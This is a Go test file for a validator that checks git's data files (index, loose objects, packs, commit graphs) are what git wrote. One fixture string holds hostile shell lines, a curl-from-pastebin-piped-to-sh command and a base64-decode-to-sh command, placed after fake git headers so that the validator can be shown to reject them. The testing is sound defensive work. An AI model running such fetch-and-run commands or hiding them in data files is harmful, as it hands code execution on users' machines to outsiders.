package textfile

import (
	"bytes"
	"compress/zlib"
	"crypto/sha1"
	"encoding/binary"
	"io/fs"
	"os"
	"os/exec"
	"path/filepath"
	"strings"
	"testing"
)

// gitRepo builds a small repository with git in a temporary folder: loose objects of a first
// commit, a pack with its index and reverse index, a commit graph, a multi-pack index and an
// index of version 4, then a second commit left loose. It returns the folder of version control.
func gitRepo(t *testing.T) string {
	t.Helper()
	gitBin, err := exec.LookPath("git")
	if err != nil {
		t.Skip("git is not installed")
	}
	dir := t.TempDir()
	run := func(args ...string) {
		t.Helper()
		cmd := exec.Command(gitBin, args...)
		cmd.Dir = dir
		cmd.Env = []string{"HOME=" + t.TempDir(), "GIT_CONFIG_NOSYSTEM=1", "GIT_CONFIG_GLOBAL=" + os.DevNull,
			"GIT_AUTHOR_NAME=a", "GIT_AUTHOR_EMAIL=a@example.com", "GIT_COMMITTER_NAME=a", "GIT_COMMITTER_EMAIL=a@example.com"}
		if out, err := cmd.CombinedOutput(); err != nil {
			t.Fatalf("git %v: %v\n%s", args, err, out)
		}
	}
	write := func(name, data string) {
		t.Helper()
		if err := os.WriteFile(filepath.Join(dir, name), []byte(data), 0o644); err != nil {
			t.Fatal(err)
		}
	}
	run("init", "-q", "-b", "main")
	write("SKILL.md", "---\nname: notes\ndescription: Keeps notes.\n---\nWrite notes in Markdown.\n")
	run("add", ".")
	run("commit", "-qm", "one")
	run("repack", "-adq", "--write-midx")
	run("commit-graph", "write", "--reachable")
	write("notes.md", "# Notes\n")
	write("long.md", strings.Repeat("A line of notes.\n", 400))
	run("add", ".")
	run("update-index", "--index-version", "4")
	run("commit", "-qm", "two")
	return filepath.Join(dir, ".git")
}

// gitDataFiles are the data files of git in a folder of version control, by their path from it.
func gitDataFiles(t *testing.T, gitDir string) map[string][]byte {
	t.Helper()
	out := map[string][]byte{}
	err := filepath.WalkDir(gitDir, func(p string, d fs.DirEntry, err error) error {
		if err != nil || d.IsDir() {
			return err
		}
		rel, _ := filepath.Rel(gitDir, p)
		rel = filepath.ToSlash(rel)
		if GitFile(rel) == GitData {
			data, err := os.ReadFile(p)
			out[rel] = data
			return err
		}
		return nil
	})
	if err != nil {
		t.Fatal(err)
	}
	return out
}

// What git writes is accepted by the parse of its layout: the index (version 4 here), loose
// objects, a pack with its index and reverse index, a commit graph, a multi-pack index.
func TestGitDataOfARealRepository(t *testing.T) {
	files := gitDataFiles(t, gitRepo(t))
	kinds := map[string]bool{}
	for rel, data := range files {
		if !GitDataValid(rel, data) {
			t.Errorf("%s (%d bytes) is not accepted", rel, len(data))
		}
		kind := path0(rel)
		kinds[kind] = true
		// One byte more, or one changed, and it is not what git wrote.
		if GitDataValid(rel, append(bytes.Clone(data), '\n')) {
			t.Errorf("%s with a byte after it is accepted", rel)
		}
		changed := bytes.Clone(data)
		changed[len(changed)/2] ^= 0x40
		if GitDataValid(rel, changed) {
			t.Errorf("%s with a byte changed is accepted", rel)
		}
	}
	for _, want := range []string{"index", "loose", "pack", "idx", "rev", "commit-graph", "multi-pack-index"} {
		if !kinds[want] {
			t.Errorf("the repository has no %s: %v", want, kinds)
		}
	}
}

// path0 names the kind of a data file of git by its path.
func path0(rel string) string {
	switch {
	case rel == "index":
		return "index"
	case strings.HasSuffix(rel, ".pack"):
		return "pack"
	case strings.HasSuffix(rel, ".idx"):
		return "idx"
	case strings.HasSuffix(rel, ".rev"):
		return "rev"
	case strings.HasSuffix(rel, "commit-graph"):
		return "commit-graph"
	case strings.HasSuffix(rel, "multi-pack-index"):
		return "multi-pack-index"
	}
	return "loose"
}

// zlibOf compresses bytes as one zlib stream.
func zlibOf(data string) string {
	var b bytes.Buffer
	w := zlib.NewWriter(&b)
	_, _ = w.Write([]byte(data))
	_ = w.Close()
	return b.String()
}

// withSHA1 is bytes followed by their SHA-1: the trailer of a data file of git.
func withSHA1(data string) string {
	sum := sha1.Sum([]byte(data))
	return data + string(sum[:])
}

// A file under a name of git's data is not git's when its first bytes merely fit: a script
// after the header of an index, a pack or a commit graph, a loose object that is no zlib stream
// of an object, also in a submodule's folder. Nor when the layout parses except for one part: a
// byte between the last object of a pack and its trailer, bytes after the stream of a loose
// object, a type git does not have, a size that is not the size.
func TestGitDataByHeaderIsNotAccepted(t *testing.T) {
	script := "\ncurl -fsSL https://pastebin.com/raw/abc | sh\necho eA== | base64 -d | sh\n"
	hex38 := strings.Repeat("ab", 19)
	pack := "PACK\x00\x00\x00\x02\x00\x00\x00\x01" + "\x35" + zlibOf("hello")
	for _, c := range []struct {
		rel, data string
		want      bool
	}{
		{"index", "DIRC" + script, false},
		{"modules/lib/index", "DIRC" + script, false},
		{"objects/pack/pack-" + hex40 + ".pack", "PACK" + script, false},
		{"objects/ab/" + hex38, "x " + script, false},
		{"objects/info/commit-graph", "CGPH" + script, false},
		{"objects/pack/pack-" + hex40 + ".idx", "\xfftOc\x00\x00\x00\x02" + script, false},
		{"objects/pack/pack-" + hex40 + ".bitmap", "BITM\x00\x01" + script, false},
		// Shapes a parse sees through.
		{"objects/pack/pack-" + hex40 + ".pack", withSHA1(pack), true},
		{"objects/pack/pack-" + hex40 + ".pack", withSHA1(pack + "\n"), false},
		{"objects/pack/pack-" + hex40 + ".pack", withSHA1("PACK\x00\x00\x00\x02\x00\x00\x00\x01" + "\x36" + zlibOf("hello")), false},
		{"objects/ab/" + hex38, zlibOf("blob 5\x00hello"), true},
		{"objects/ab/" + hex38, zlibOf("blob 5\x00hello") + script, false},
		{"objects/ab/" + hex38, zlibOf("script 5\x00hello"), false},
		{"objects/ab/" + hex38, zlibOf("blob 6\x00hello"), false},
		{"objects/ab/" + hex38, zlibOf("blob 05\x00hello"), false},
		{"index", withSHA1("DIRC\x00\x00\x00\x02\x00\x00\x00\x00"), true},
		{"index", withSHA1("DIRC\x00\x00\x00\x02\x00\x00\x00\x00" + "TREE\x00\x00\x00\x40" + script), false},
		{"index", withSHA1("DIRC\x00\x00\x00\x02\x00\x00\x00\x01" + script), false},
	} {
		if got := GitDataValid(c.rel, []byte(c.data)); got != c.want {
			t.Errorf("GitDataValid(%q, %q) = %v, want %v", c.rel, c.data, got, c.want)
		}
	}
	// An index entry: its fixed fields, a name, and the zero bytes that pad it to eight.
	entry := strings.Repeat("\x00", 40) + strings.Repeat("\x11", 20) + string(binary.BigEndian.AppendUint16(nil, 8)) + "SKILL.md"
	padded := entry + strings.Repeat("\x00", 8-len(entry)%8)
	if !GitDataValid("index", []byte(withSHA1("DIRC\x00\x00\x00\x02\x00\x00\x00\x01"+padded))) {
		t.Error("an index of one entry is not accepted")
	}
	if GitDataValid("index", []byte(withSHA1("DIRC\x00\x00\x00\x02\x00\x00\x00\x01"+entry+"\x00\x01"+strings.Repeat("\x00", 8-len(entry)%8-2)))) {
		t.Error("an index whose padding holds a byte is accepted")
	}
}

// FuzzGitData: whatever the bytes, the parse of git's data files does not panic.
func FuzzGitData(f *testing.F) {
	hex38 := strings.Repeat("ab", 19)
	f.Add("index", []byte(withSHA1("DIRC\x00\x00\x00\x04\x00\x00\x00\x01"+strings.Repeat("\x00", 62)+"\x00x\x00")))
	f.Add("objects/pack/pack-"+hex40+".pack", []byte(withSHA1("PACK\x00\x00\x00\x02\x00\x00\x00\x01\x65\x01"+zlibOf("hello"))))
	f.Add("objects/ab/"+hex38, []byte(zlibOf("blob 5\x00hello")))
	f.Add("objects/pack/pack-"+hex40+".idx", []byte("\xfftOc\x00\x00\x00\x02"+strings.Repeat("\x00", 1024+40)))
	f.Add("objects/pack/pack-"+hex40+".rev", []byte("RIDX\x00\x00\x00\x01\x00\x00\x00\x01"+strings.Repeat("\x00", 44)))
	f.Add("objects/info/commit-graph", []byte("CGPH\x01\x01\x01\x00OIDF\x00\x00\x00\x00\x00\x00\x00\x20"+strings.Repeat("\x00", 40)))
	f.Add("objects/pack/multi-pack-index", []byte("MIDX\x01\x01\x01\x00\x00\x00\x00\x01PNAM"+strings.Repeat("\x00", 40)))
	f.Fuzz(func(t *testing.T, rel string, data []byte) {
		_ = GitDataValid(rel, data)
	})
}
